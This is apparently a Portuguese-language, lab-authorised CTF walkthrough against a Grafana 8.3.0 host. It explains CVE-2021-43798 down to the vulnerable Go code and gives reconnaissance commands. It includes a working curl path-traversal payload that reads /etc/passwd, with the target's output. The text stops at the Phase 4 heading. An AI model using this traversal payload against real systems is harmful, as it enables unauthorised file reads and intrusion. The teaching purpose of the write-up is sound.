---
tags: [ctf, walkthrough, didatico, grafana, cve-2021-43798, path-traversal, sqlite, pbkdf2, aes, ssh, debugfs, disk-group, privilege-escalation, oscp]
alvo: 192.168.135.181
servico: Grafana 8.3.0 (porta 3000), OpenSSH 8.2p1 (porta 22), Prometheus (porta 9090)
cve: CVE-2021-43798 (https://nvd.nist.gov/vuln/detail/CVE-2021-43798)
nivel: intermediario
status: comprometido (root)
data: 2026-07-13
---

# Walkthrough Didático - Grafana 8.3.0 Path Traversal e Escalação via Grupo disk

> **Objetivo deste documento:** ensinar, desde os conceitos básicos, como o host `192.168.135.181` foi comprometido. O processo parte da enumeração, passa pela leitura arbitrária de arquivos no Grafana 8.3.0, recupera e descriptografa uma senha armazenada no SQLite, reutiliza a credencial no SSH e termina explorando a associação indevida ao grupo `disk` para ler a chave SSH privada do root diretamente do filesystem ext4.
>
> Todas as saídas apresentadas foram obtidas nesta máquina. Quando uma saída foi filtrada pelo próprio comando, isso é indicado explicitamente. Não há saídas fabricadas nem comandos apresentados como executados sem terem sido testados.

> **Nota de revisão didática:** a primeira versão saltava da identificação do
> Grafana diretamente para `/api/health` e para o payload de traversal, sem
> declarar a origem desse conhecimento. Esta versão corrige a lacuna: diferencia
> enunciado, enumeração, documentação do produto, pesquisa de CVE, advisory,
> código-fonte e evidência produzida pelo alvo.

---

## Como usar este documento

Cada etapa contém cinco blocos:

1. **O que fazer:** o comando exato, pronto para copiar e colar.
2. **Como o comando foi montado:** cada opção e valor explicado no contexto desta máquina.
3. **Saída obtida:** evidência real retornada pelo alvo.
4. **O que observar:** como interpretar manualmente a saída.
5. **Por quê / Decisão:** qual hipótese foi confirmada e por que o próximo passo faz sentido.

As credenciais e flags aparecem porque este é um laboratório autorizado. Não reutilize os comandos contra sistemas fora de escopo.

---

## Índice

1. [Pré-requisitos](#1-pré-requisitos)
2. [Como pensar - mapa mental da exploração](#2-como-pensar---mapa-mental-da-exploração)
3. [Conceitos fundamentais](#3-conceitos-fundamentais)
4. [Fase 1 - Reconhecimento de rede](#4-fase-1---reconhecimento-de-rede)
5. [Fase 2 - Identificação exata do Grafana](#5-fase-2---identificação-exata-do-grafana)
6. [Fase 3 - Confirmação da travessia de diretório](#6-fase-3---confirmação-da-travessia-de-diretório)
7. [Fase 4 - Extração da configuração e do banco SQLite](#7-fase-4---extração-da-configuração-e-do-banco-sqlite)
8. [Fase 5 - Localização da credencial cifrada](#8-fase-5---localização-da-credencial-cifrada)
9. [Fase 6 - Entendendo e revertendo a criptografia](#9-fase-6---entendendo-e-revertendo-a-criptografia)
10. [Fase 7 - Acesso inicial por SSH](#10-fase-7---acesso-inicial-por-ssh)
11. [Fase 8 - Enumeração local e flag de usuário](#11-fase-8---enumeração-local-e-flag-de-usuário)
12. [Fase 9 - Escalação via grupo disk e debugfs](#12-fase-9---escalação-via-grupo-disk-e-debugfs)
13. [Fase 10 - Login como root e flags](#13-fase-10---login-como-root-e-flags)
14. [Troubleshooting real](#14-troubleshooting-real)
15. [Cadeia de exploração resumida](#15-cadeia-de-exploração-resumida)
16. [Causa-raiz e correções](#16-causa-raiz-e-correções)
17. [Checklist - o que sempre observar](#17-checklist---o-que-sempre-observar)
18. [Glossário](#18-glossário)
19. [Referências](#19-referências)

---

## 1. Pré-requisitos

### Ambiente usado

| Item | Valor real usado |
|---|---|
| IP do alvo | `192.168.135.181` |
| Sistema do atacante | Linux com shell Zsh |
| Data da exploração | `2026-07-13` |
| Portas confirmadas | `22/tcp`, `3000/tcp`, `9090/tcp` |
| Usuário inicial obtido | `sysadmin` |
| Filesystem raiz do alvo | ext4 em `/dev/sda2` |

### Ferramentas

| Ferramenta | Objetivo nesta exploração | Verificação/instalação típica |
|---|---|---|
| `nmap` | Descobrir portas, serviços e versões | `nmap --version` |
| `curl` | Fazer requisições HTTP preservando o caminho vulnerável | `curl --version` |
| `sqlite3` | Consultar o banco do Grafana | `sqlite3 --version` |
| Python 3 | Derivar a chave PBKDF2-HMAC-SHA256 | `python3 --version` |
| `openssl` | Descriptografar o ciphertext AES-256-CFB | `openssl version` |
| `sshpass` | Automatizar o teste da senha recuperada no SSH | `which sshpass` |
| `ssh` e `scp` | Obter sessões remotas e transferir a chave extraída | `ssh -V` |
| `ssh-keygen` | Validar que a chave privada extraída é íntegra | `ssh-keygen -h` |
| `debugfs` | Ler inodes e arquivos diretamente de um filesystem ext2/ext3/ext4 | já estava instalado no alvo |

> **Nota:** não foi preciso instalar bibliotecas Python. A tentativa de importar `Crypto.Cipher` falhou, por isso a solução final usou apenas `hashlib`, que faz parte da biblioteca padrão do Python, e o OpenSSL já instalado.

---

## 2. Como pensar - mapa mental da exploração

Antes dos comandos, memorize a relação causal entre as etapas:

```text
[Nmap]
22/tcp SSH | 3000/tcp Grafana | 9090/tcp Prometheus
                    |
                    v
[API pública /api/health]
Grafana 8.3.0 confirmado
                    |
                    v
[CVE-2021-43798 - https://nvd.nist.gov/vuln/detail/CVE-2021-43798]
Path traversal em /public/plugins/<plugin-id>/
                    |
                    v
[/etc/passwd]
Leitura arbitrária confirmada + usuário sysadmin descoberto
                    |
                    v
[/etc/grafana/grafana.ini]       [/var/lib/grafana/grafana.db]
secret_key do Grafana            credencial cifrada do Prometheus
                    \             /
                     v           v
[PBKDF2-HMAC-SHA256 + AES-256-CFB]
Senha em texto claro: SuperSecureP@ssw0rd
                    |
                    v
[SSH como sysadmin]
uid=1001, grupo adicional disk (GID 6)
                    |
                    v
[findmnt + lsblk]
Filesystem raiz = ext4 em /dev/sda2
                    |
                    v
[debugfs]
Ler /root/.ssh/id_rsa diretamente do dispositivo bruto
                    |
                    v
[SSH com chave privada]
uid=0(root) + local.txt + proof.txt
```

### Analogia da cadeia

Imagine um prédio:

- O Grafana é a recepção.
- A travessia de diretório permite ignorar os corredores permitidos e subir usando `../` até chegar ao arquivo desejado.
- O banco contém um cofre com uma senha, enquanto o arquivo de configuração contém a combinação necessária para abrir esse cofre.
- A senha abre a porta do usuário `sysadmin` via SSH.
- O grupo `disk` entrega ao usuário uma cópia bruta de todo o prédio, inclusive dos quartos que as permissões normais dizem que ele não pode visitar.
- O `debugfs` funciona como uma lupa que interpreta essa cópia bruta e localiza diretamente o arquivo da chave do root.

---

## 3. Conceitos fundamentais

### 3.1 O que é path traversal

Aplicações web normalmente montam caminhos no servidor a partir de uma entrada controlada pelo cliente. Se a aplicação espera algo como:

```text
/usr/share/grafana/public/plugins/alertlist/
```

e não normaliza corretamente sequências `../`, o cliente pode pedir:

```text
/usr/share/grafana/public/plugins/alertlist/../../../../../../../../etc/passwd
```

Cada `../` significa "subir um diretório". Depois de subir até `/`, o restante do caminho aponta para `/etc/passwd`. O efeito prático é **leitura arbitrária de arquivos** acessíveis ao processo do Grafana.

#### O que existe antes do primeiro `../`

O payload não começa diretamente com `../../etc/passwd`. Ele precisa primeiro
entrar em uma rota que o Grafana trate como arquivo de plugin:

```text
/public/plugins/alertlist/
```

Essa rota pode ser dividida assim:

| Segmento | Significado |
|---|---|
| `/public/` | Área HTTP usada pelo Grafana para servir recursos estáticos sem exigir login |
| `plugins/` | Namespace de recursos pertencentes a plugins |
| `alertlist/` | ID de um plugin embutido no Grafana; não é um diretório descoberto por fuzzing nesta máquina |
| `../../` | Parte controlada pelo cliente que tenta escapar do diretório físico do plugin |
| `etc/passwd` | Arquivo Linux escolhido como prova de leitura |

O ponto vulnerável não é qualquer URL do Grafana. A CVE atinge especificamente
o mecanismo que resolve arquivos de plugins instalados. Uma requisição como
`/../../etc/passwd` na raiz do servidor não teria o mesmo significado, porque não
passaria pelo handler vulnerável de recursos de plugin.

#### Por que o bug existe no código

O código-fonte exato da tag v8.3.0 registra a rota pública antes do grupo de APIs
autenticadas:

```go
r.Get("/public/plugins/:pluginId/*", hs.getPluginAssets)
```

Fonte: https://github.com/grafana/grafana/blob/v8.3.0/pkg/api/api.go

Isso explica por que não foi necessário login. A rota recebe dois valores:

- `:pluginId`: neste caso, `alertlist`;
- `*`: tudo o que vem depois, incluindo a sequência de travessia.

Dentro de `getPluginAssets`, a versão vulnerável fazia essencialmente:

```go
requestedFile := filepath.Clean(web.Params(c.Req)["*"])
pluginFilePath := filepath.Join(plugin.PluginDir, requestedFile)
f, err := os.Open(pluginFilePath)
```

Fonte: https://github.com/grafana/grafana/blob/v8.3.0/pkg/api/plugins.go

O erro lógico está em considerar `filepath.Clean` uma barreira de segurança:

1. `Clean` simplifica o caminho, mas não rejeita um resultado que começa com
   `../`.
2. `Join` combina o diretório legítimo do plugin com o caminho controlado pelo
   cliente.
3. Se o segundo valor contém níveis suficientes de `../`, o resultado deixa o
   diretório do plugin.
4. `os.Open` abre o caminho final sem verificar se ele ainda começa pelo diretório
   autorizado do plugin.

Em pseudocódigo, o comportamento perigoso é:

```text
diretório permitido = /usr/share/grafana/public/app/plugins/panel/alertlist
entrada do usuário  = ../../../../../../../../etc/passwd

Join + resolução    = /etc/passwd
```

Uma validação segura precisaria rejeitar caminhos absolutos e componentes `..`,
ou calcular o caminho final e provar que ele permanece dentro de `plugin.PluginDir`
antes de chamar `os.Open`.

#### De onde veio o nome `alertlist`

`alertlist` não foi adivinhado e também não apareceu no Nmap. O advisory oficial
do próprio projeto Grafana declara que a rota vulnerável é
`<grafana_host_url>/public/plugins/<plugin-id>/` e lista plugins pré-instalados,
incluindo `alertlist`, `prometheus`, `mysql`, `text` e `timeseries`.

Referência: https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p

O advisory explica ainda que toda instalação traz plugins embutidos. Por isso um
atacante não precisa primeiro instalar ou descobrir um plugin personalizado:
basta escolher um ID conhecido da lista oficial. `alertlist` foi usado porque é
o primeiro exemplo comum nos PoCs públicos. Ele não possui uma propriedade
especial; outro plugin instalado também serviria.

#### Por que há oito sequências `../`

Na instalação Linux empacotada, o Grafana fica sob `/usr/share/grafana`, e o
plugin embutido encontra-se abaixo de uma árvore equivalente a:

```text
/usr/share/grafana/public/app/plugins/panel/alertlist/
```

Contando os componentes desde a raiz:

```text
1 usr
2 share
3 grafana
4 public
5 app
6 plugins
7 panel
8 alertlist
```

Assim, oito `../` são suficientes para voltar até `/`. O payload usado foi:

```text
../../../../../../../../etc/passwd
```

Os exploits públicos frequentemente usam ainda mais níveis. Isso é uma técnica
de tolerância: em sistemas Unix, tentar subir de `/` com outro `..` continua em
`/`. Portanto, níveis excedentes normalmente não quebram o caminho, enquanto
níveis insuficientes deixariam a busca presa dentro de `/usr/share/grafana`.

É importante ser honesto sobre a origem desse número: durante a exploração
original ele não foi obtido por uma enumeração incremental de quatro, seis e oito
níveis. Foi usado como um payload conservador conhecido para esta CVE. A árvore
física acima explica por que funcionou nesta instalação.

### 3.2 Por que `curl --path-as-is` é indispensável

Clientes HTTP podem simplificar `a/../b` para `b` antes de enviar a requisição. Isso destruiria o payload. A opção `--path-as-is` manda o caminho literalmente, mantendo todos os `../` para que sejam processados pelo servidor vulnerável.

Há dois componentes diferentes capazes de normalizar o caminho:

1. **O cliente HTTP:** o próprio `curl` pode resolver `diretorio/../arquivo`
   antes de enviar a requisição.
2. **Um proxy reverso:** nginx, Envoy ou outro intermediário pode normalizar a
   URI antes de entregá-la ao Grafana.

A vulnerabilidade só é alcançada se os componentes `../` chegarem ao Grafana.
Por isso `--path-as-is` significa literalmente "envie o path como foi escrito".
Essa opção não explora nada sozinha; ela apenas impede que o cliente conserte o
payload antes do servidor vulnerável recebê-lo.

Compare conceitualmente:

```text
Sem --path-as-is:
curl pode transformar /public/plugins/alertlist/../../etc/passwd em outro path normalizado

Com --path-as-is:
o servidor recebe /public/plugins/alertlist/../../etc/passwd literalmente
```

Durante a revisão deste relatório foi tentada uma comparação prática com e sem
`--path-as-is`, mas o alvo já estava offline. A tentativa e a saída real estão na
seção [14.5](#145-revalidação-http-impossível-após-o-alvo-ficar-offline). Nenhuma
resposta da aplicação foi inventada para preencher essa lacuna.

### 3.3 Hash não é criptografia

O banco também possui hashes de login de usuários do Grafana, mas um hash é unidirecional e normalmente exige cracking. O campo `secure_json_data` da fonte Prometheus é diferente: ele contém um segredo **cifrado**, que precisa ser recuperado pelo Grafana em texto claro para autenticar no serviço. Se temos o ciphertext e a `secret_key`, podemos reproduzir a descriptografia.

### 3.4 PBKDF2 e AES nesta versão

O Grafana 8.3.0 usa:

1. os primeiros 8 bytes como salt;
2. PBKDF2-HMAC-SHA256 com 10.000 iterações para derivar uma chave AES de 32 bytes;
3. os 16 bytes seguintes como IV;
4. o restante como ciphertext AES-256-CFB.

O layout do valor decodificado é:

```text
[ salt: 8 bytes ][ IV: 16 bytes ][ ciphertext: bytes restantes ]
```

### 3.5 Por que o grupo disk equivale quase a root

As permissões tradicionais são aplicadas quando o kernel abre `/root/.ssh/id_rsa` pelo caminho normal. Porém, um membro do grupo `disk` consegue ler dispositivos como `/dev/sda2`. Esse dispositivo contém os blocos brutos do filesystem inteiro. O `debugfs` interpreta esses blocos, encontra os inodes e lê arquivos sem depender das permissões normais dos caminhos montados.

---

## 4. Fase 1 - Reconhecimento de rede

### 4.1 Scan completo iniciado

**Objetivo:** mapear todas as 65.535 portas TCP e obter banners e scripts básicos, sem confiar apenas na descrição do laboratório.

#### O que fazer

```bash
nmap -Pn -sC -sV -p- --min-rate 2000 192.168.135.181
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Assume que o host está ativo e pula descoberta por ping | Evita falso negativo caso ICMP esteja bloqueado |
| `-sC` | Executa o conjunto padrão de scripts NSE | Coleta títulos HTTP, robots.txt e chaves públicas SSH |
| `-sV` | Faz detecção de versão | A versão do Grafana é decisiva para correlacionar com a CVE |
| `-p-` | Varre todas as portas TCP de 1 a 65535 | Permite encontrar serviços fora do top 1000 |
| `--min-rate 2000` | Solicita pelo menos 2.000 probes por segundo | Acelera o scan no laboratório controlado |
| `192.168.135.181` | Endereço do alvo | Valor fornecido para este laboratório |

#### Saída obtida

O scan levou aproximadamente 115 segundos e terminou com a saída abaixo. O cabeçalho, as chaves SSH e o rodapé do Nmap foram removidos apenas para evitar repetição nesta seção (**saída truncada - a real é maior**):

```text
Warning: 192.168.135.181 giving up on port because retransmission cap hit (10).
Nmap scan report for 192.168.135.181
Host is up (0.15s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
3000/tcp open  http    Grafana http
| http-robots.txt: 1 disallowed entry
|_/
| http-title: Grafana
|_Requested resource was /login
9090/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
| http-title: Prometheus Time Series Collection and Processing Server
|_Requested resource was /graph
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

#### O que observar

- `22/tcp`: existe uma rota futura para acesso interativo, caso uma credencial ou chave seja encontrada.
- `3000/tcp`: o Nmap identifica diretamente o Grafana.
- `9090/tcp`: o título revela Prometheus, que mais tarde explica a fonte de dados encontrada no banco.
- O aviso sobre retransmissões indica perda ou latência, mas não invalida as três portas abertas confirmadas.

#### Por quê / Decisão

O scan completo ainda não tinha apresentado resultados após cerca de um minuto. Em vez de aguardar sem avançar, foi executado um scan direcionado nas portas previstas pelo laboratório. O scan completo foi mantido e posteriormente revelou também a porta 9090.

### 4.2 Scan direcionado durante a espera

**Objetivo:** confirmar rapidamente SSH e Grafana enquanto a descoberta completa continuava.

#### O que fazer

```bash
nmap -Pn -sC -sV -p22,3000 192.168.135.181
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Não depende de resposta ICMP | O alvo já estava sendo tratado como ativo |
| `-sC` | Executa scripts NSE padrão | Coleta título, robots.txt e fingerprints SSH |
| `-sV` | Identifica versões | Confirma OpenSSH e o produto web |
| `-p22,3000` | Limita o scan às duas portas descritas pelo lab | Permite obter resultado imediato sem cancelar o scan completo |

#### Saída obtida

O cabeçalho, o teste auxiliar `http-trane-info` e o rodapé padrão do Nmap foram omitidos (**saída truncada - a real é maior**). A parte de serviços foi:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 c1:99:4b:95:22:25:ed:0f:85:20:d3:63:b4:48:bb:cf (RSA)
|   256 0f:44:8b:ad:ad:95:b8:22:6a:f0:36:ac:19:d0:0e:f3 (ECDSA)
|_  256 32:e1:2a:6c:cc:7c:e6:3e:23:f4:80:8d:33:ce:9b:3a (ED25519)
3000/tcp open  http    Grafana http
| http-robots.txt: 1 disallowed entry
|_/
| http-title: Grafana
|_Requested resource was /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

#### O que observar

O produto está confirmado, mas a versão ainda não aparece. Procurar um exploit antes de confirmar a versão seria prematuro; o próximo passo deve consultar uma fonte pública do próprio Grafana.

#### Por quê / Decisão

A hipótese agora é: "se a instância for Grafana 8.3.0, ela pode estar dentro da faixa vulnerável à CVE-2021-43798 (https://nvd.nist.gov/vuln/detail/CVE-2021-43798)". Primeiro confirmamos a versão; somente depois testamos o payload.

---

## 5. Fase 2 - Identificação exata do Grafana

### 5.0 De onde veio `/api/health`

Esta é uma distinção importante entre **descoberta no alvo** e **conhecimento do
produto**.

O Nmap descobriu somente que a porta 3000 servia uma aplicação chamada Grafana.
Ele não revelou `/api/health`. Esse endpoint veio da documentação pública da API
HTTP do Grafana, não de brute force de diretórios nesta sessão.

A sequência de raciocínio foi:

```text
Nmap mostra "Grafana" na porta 3000
                 |
                 v
Agora sabemos qual produto pesquisar
                 |
                 v
Documentação oficial do Grafana -> seção Health API
                 |
                 v
GET /api/health retorna commit, banco e versão
```

A documentação oficial registra literalmente `GET /api/health` como a Health
API e mostra uma resposta JSON contendo `commit`, `database` e `version`:

https://grafana.com/docs/grafana/latest/developer-resources/api-reference/http-api/api-legacy/other/#health-api

Portanto, não houve uma enumeração de diretórios que encontrou esse endpoint.
Foi uma consulta orientada pelo fingerprint do produto. Esse é um procedimento
normal em pentest: depois de identificar uma tecnologia, consultar sua
documentação oficial, estrutura padrão e endpoints públicos reduz ruído e evita
fuzzing sem direção.

Também havia uma segunda fonte de contexto: a própria descrição deste laboratório
já afirmava que o objetivo envolvia Grafana 8.3.0. Mesmo assim, não tratamos essa
descrição como prova; `/api/health` foi usado para validar no alvo que a versão
realmente correspondia ao enunciado.

### 5.1 Consultar a API pública de saúde

**Objetivo:** obter a versão exata sem autenticação usando o endpoint de saúde da própria aplicação.

#### O que fazer

```bash
curl -sS --max-time 15 http://192.168.135.181:3000/api/health
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Cliente HTTP de linha de comando | Permite observar diretamente a resposta da API |
| `-sS` | Oculta progresso, mas mantém erros | Produz JSON limpo sem esconder falhas de conexão |
| `--max-time 15` | Encerra após 15 segundos | Evita que o terminal fique preso em caso de indisponibilidade |
| `/api/health` | Endpoint público de saúde do Grafana | Expõe versão e estado do banco nesta configuração |

#### Saída obtida

```json
{
  "commit": "914fcedb72",
  "database": "ok",
  "version": "8.3.0"
}
```

#### O que observar

- `version: 8.3.0` confirma exatamente a versão indicada pelo laboratório.
- `database: ok` mostra que o backend de persistência está operacional.
- A resposta não exigiu cookie, token ou credenciais.

#### Por quê / Decisão

A versão 8.3.0 é afetada pela CVE-2021-43798. Referência técnica: https://nvd.nist.gov/vuln/detail/CVE-2021-43798. Com a versão confirmada por evidência, o teste seguinte usa um arquivo de baixo impacto, `/etc/passwd`, para validar leitura arbitrária.

---

## 6. Fase 3 - Confirmação da travessia de diretório

### 6.0 Transparência: por que path traversal foi testado

O path traversal não foi descoberto por comportamento anormal durante fuzzing.
A descrição fornecida para o laboratório já dizia explicitamente:

```text
Grafana v8.3.0
explorar vulnerabilidade de travessia de diretório
extrair arquivos de configuração e banco de dados
```

Isso criou a hipótese inicial. A confirmação técnica veio da combinação de três
fontes:

1. `/api/health` comprovou que o alvo realmente executava Grafana 8.3.0.
2. O advisory oficial confirmou que 8.3.0 era vulnerável e forneceu o formato da
   rota de plugins.
3. A base local do Exploit-DB possuía o exploit 50581 para essa versão
   (https://www.exploit-db.com/exploits/50581).

Sem a descrição do laboratório, o processo correto seria identificar produto e
versão, pesquisar vulnerabilidades conhecidas e somente então testar a CVE. A
subseção seguinte reconstrói explicitamente essa pesquisa.

### 6.1 Correlacionar produto e versão com exploit público

**Objetivo:** transformar a informação `Grafana 8.3.0` em uma hipótese de
vulnerabilidade verificável, em vez de saltar diretamente para um payload.

#### O que fazer

```bash
searchsploit 'Grafana 8.3.0'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `searchsploit` | Pesquisa a cópia local da base Exploit-DB (https://www.exploit-db.com/) | É rápido, offline e relaciona produto/versão a exploits conhecidos |
| `'Grafana 8.3.0'` | Termo exato entre aspas | Usa o produto do Nmap e a versão da Health API |

#### Saída obtida

Este comando foi executado durante a revisão didática do relatório, depois que a
lacuna foi apontada. A saída real foi:

```text
Exploit Title                                |  Path
Grafana 8.3.0 - Directory Traversal and Arbit | multiple/webapps/50581.py
Shellcodes: No Results
```

#### O que observar

- A descrição começa com `Directory Traversal and Arbitrary File Read`.
- O ID local é `50581`.
- O resultado coincide com a classe de vulnerabilidade informada pelo laboratório.

#### Por quê / Decisão

O SearchSploit é um índice, não uma prova de que o alvo é vulnerável. O próximo
passo é obter os metadados e ler a fonte oficial antes de enviar o payload.

### 6.2 Obter os metadados do exploit e conferir o advisory

**Objetivo:** descobrir CVE, URL de referência e caminho local sem executar código
de terceiros.

> **Não executado nesta máquina — referência didática apenas:** o script
> `50581.py` não foi usado para explorar o alvo. A exploração foi manual com
> `curl`. Ele foi consultado apenas como referência pública.

#### O que fazer

```bash
searchsploit -p 50581
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `-p` | Mostra caminho completo e metadados do exploit | Permite localizar e inspecionar sem executar |
| `50581` | ID retornado na pesquisa anterior | O número não surgiu do nada; veio da saída de `searchsploit` |

#### Saída obtida

```text
Exploit: Grafana 8.3.0 - Directory Traversal and Arbitrary File Read
URL: https://www.exploit-db.com/exploits/50581
Path: /usr/share/exploitdb/exploits/multiple/webapps/50581.py
Codes: CVE-2021-43798
Verified: False
File Type: Python script, ASCII text executable
```

#### O que observar

- `Verified: False` significa que não devemos confiar cegamente no script.
- O identificador é CVE-2021-43798:
  https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- O exploit aponta para o advisory mantido pelo próprio Grafana:
  https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p

O advisory oficial informa quatro fatos que explicam o payload:

| Fato do advisory | Consequência operacional |
|---|---|
| Versões afetadas: 8.0.0 até 8.3.0 | A versão 8.3.0 confirmada está no limite vulnerável |
| Rota vulnerável: `/public/plugins/<plugin-id>/` | O payload precisa passar pela rota de assets de plugin |
| Qualquer plugin instalado serve | Não dependemos especificamente de `alertlist` |
| Plugins como `alertlist` e `prometheus` vêm pré-instalados | Não é necessário enumerar ou instalar plugin customizado |

#### Por quê / Decisão

Agora o payload não é mais um texto misterioso copiado de um walkthrough. Cada
parte foi derivada de uma fonte: host e porta do Nmap, versão da Health API, rota
e IDs de plugins do advisory, e arquivo de prova do conhecimento básico de Linux.

#### Por que não foi necessário usar feroxbuster ou ffuf

Enumeração não significa apenas brute force de diretórios. Há pelo menos quatro
formas complementares de aumentar conhecimento sobre uma aplicação:

1. **Enumeração de rede:** Nmap identifica portas e produtos.
2. **Fingerprinting da aplicação:** título, headers e APIs públicas revelam versão.
3. **Pesquisa orientada pelo produto:** documentação, advisories e bases de CVE
   revelam estruturas que não aparecem em wordlists genéricas.
4. **Content discovery:** ferramentas como feroxbuster e ffuf tentam nomes de
   arquivos e diretórios quando ainda existem lacunas de rota.

Neste caso, o passo 3 forneceu a rota exata e uma lista oficial de plugins
embutidos. Rodar content discovery continuaria válido para mapear outras partes
da aplicação, mas não era necessário para construir ou justificar este payload.

Um iniciante sem o enunciado poderia seguir esta sequência reproduzível:

```text
Nmap -> Grafana
documentação da Health API -> /api/health -> versão 8.3.0
SearchSploit/NVD -> CVE-2021-43798 (https://nvd.nist.gov/vuln/detail/CVE-2021-43798)
advisory do fabricante -> /public/plugins/<plugin-id>/ + lista de IDs
teste controlado -> /etc/passwd
```

O erro da primeira versão deste relatório foi ocultar os passos de pesquisa entre
"versão 8.3.0" e "payload pronto", produzindo a falsa impressão de que os
subdiretórios haviam sido descobertos magicamente.

### 6.3 Anatomia completa da requisição vulnerável

Antes de executar, leia a URL da esquerda para a direita:

```text
http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../etc/passwd
\__/   \_____________/ \__/ \_______________________/ \_______/ \____________________/ \________/
 |            |         |              |                  |              |                 |
HTTP       alvo       porta      rota pública        plugin ID     subir até /       arquivo alvo
```

| Componente | Origem |
|---|---|
| `http://` | Nmap confirmou serviço HTTP, sem TLS, na porta 3000 |
| `192.168.135.181` | IP fornecido para o laboratório |
| `:3000` | Porta descoberta/confirmada pelo Nmap |
| `/public/plugins/` | Prefixo vulnerável publicado no advisory oficial |
| `alertlist` | Plugin embutido listado no advisory |
| oito `../` | Quantidade conservadora suficiente para sair da árvore padrão do plugin |
| `etc/passwd` | Arquivo padrão Linux, normalmente legível, usado como prova não destrutiva |

O caminho final é escrito `etc/passwd`, sem `/` inicial, porque depois dos `../`
o resolvedor já está em `/`. Concatenar `etc/passwd` forma `/etc/passwd`.

### 6.4 Ler `/etc/passwd`

**Objetivo:** confirmar a vulnerabilidade com um arquivo legível e não secreto antes de buscar configuração e banco de dados.

#### O que fazer

```bash
curl -sS --path-as-is --max-time 15 'http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Silencia progresso e mostra erros | Mantém a saída do arquivo legível |
| `--path-as-is` | Impede o curl de normalizar os `../` | Sem isso, o cliente pode remover o payload antes de enviá-lo |
| `--max-time 15` | Timeout total de 15 segundos | Falha rapidamente se o serviço parar de responder |
| `/public/plugins/alertlist/` | Prefixo de assets mais ID de plugin embutido | Ambos foram obtidos do advisory oficial, não de fuzzing no alvo |
| `../../../../../../../../` | Sobe repetidamente na árvore de diretórios | O excesso é intencional: após chegar a `/`, subir novamente continua em `/` |
| `etc/passwd` | Arquivo de prova | Confirma leitura e revela contas locais sem alterar o alvo |

#### Saída obtida

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
landscape:x:109:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
sshd:x:111:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
usbmux:x:112:46:usbmux daemon,,,:/var/lib/usbmux:/bin/false
grafana:x:113:117::/usr/share/grafana:/bin/false
prometheus:x:1000:1000::/home/prometheus:/bin/false
sysadmin:x:1001:1001::/home/sysadmin:/bin/sh
```

#### O que observar

- O conteúdo é realmente o `/etc/passwd` do alvo; portanto a travessia está confirmada.
- `grafana` usa `/usr/share/grafana`, compatível com instalação Linux empacotada.
- `prometheus` existe como usuário local, coerente com a porta 9090.
- `sysadmin` possui home `/home/sysadmin` e shell `/bin/sh`; é um candidato real para login SSH.

#### Por quê / Decisão

Agora há evidência direta de leitura arbitrária. O próximo candidato é somente
`/etc/grafana/grafana.ini`, porque a documentação oficial informa que pacotes Deb
e RPM instalam a configuração nesse caminho. Ainda não precisamos assumir onde o
banco está: primeiro lemos a configuração, e somente os campos `[paths] data` e
`[database] path` serão usados para montar `/var/lib/grafana/grafana.db`. Essa
derivação aparece passo a passo na Fase 4.

---

## 7. Fase 4 - Extração da configuração e do banco SQLite

